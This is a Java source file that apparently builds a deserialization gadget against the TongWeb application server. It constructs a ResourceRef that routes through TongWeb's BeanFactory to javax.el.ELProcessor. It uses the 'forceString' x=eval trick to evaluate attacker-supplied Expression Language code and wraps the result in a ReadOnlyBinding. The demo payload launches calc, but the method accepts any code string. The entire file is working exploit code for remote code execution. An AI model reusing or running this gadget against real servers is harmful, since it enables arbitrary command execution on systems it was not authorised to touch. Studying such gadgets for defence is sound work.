package com.gadget;

import com.tongweb.naming.ResourceRef;
import com.tongweb.xbean.naming.context.ContextUtil;
import com.tool.UnsafeTools;

import javax.naming.*;

public class XBean {
    public static void main(String[] args) throws Exception {
        getELPayloadTongWeb("Runtime.getRuntime().exec('calc')");
    }

    public static Object getELPayloadTongWeb(String code) throws Exception {
        ResourceRef ref = new ResourceRef(
                "javax.el.ELProcessor",
                null,
                null,
                null,
                true,
                "com.tongweb.naming.factory.BeanFactory",
                null
        );
        ref.add(new StringRefAddr(
                "forceString",
                "x=eval"
        ));
        ref.add(new StringRefAddr(
                "x",
                code
        ));

        Context context = (Context) UnsafeTools.getObjectByUnsafe(Class.forName("com.tongweb.xbean.naming.context.WritableContext"));

        ContextUtil.ReadOnlyBinding readOnlyBinding = new ContextUtil.ReadOnlyBinding("1diot9", ref, context);
        // readOnlyBinding.toString();
        return readOnlyBinding;
    }
}
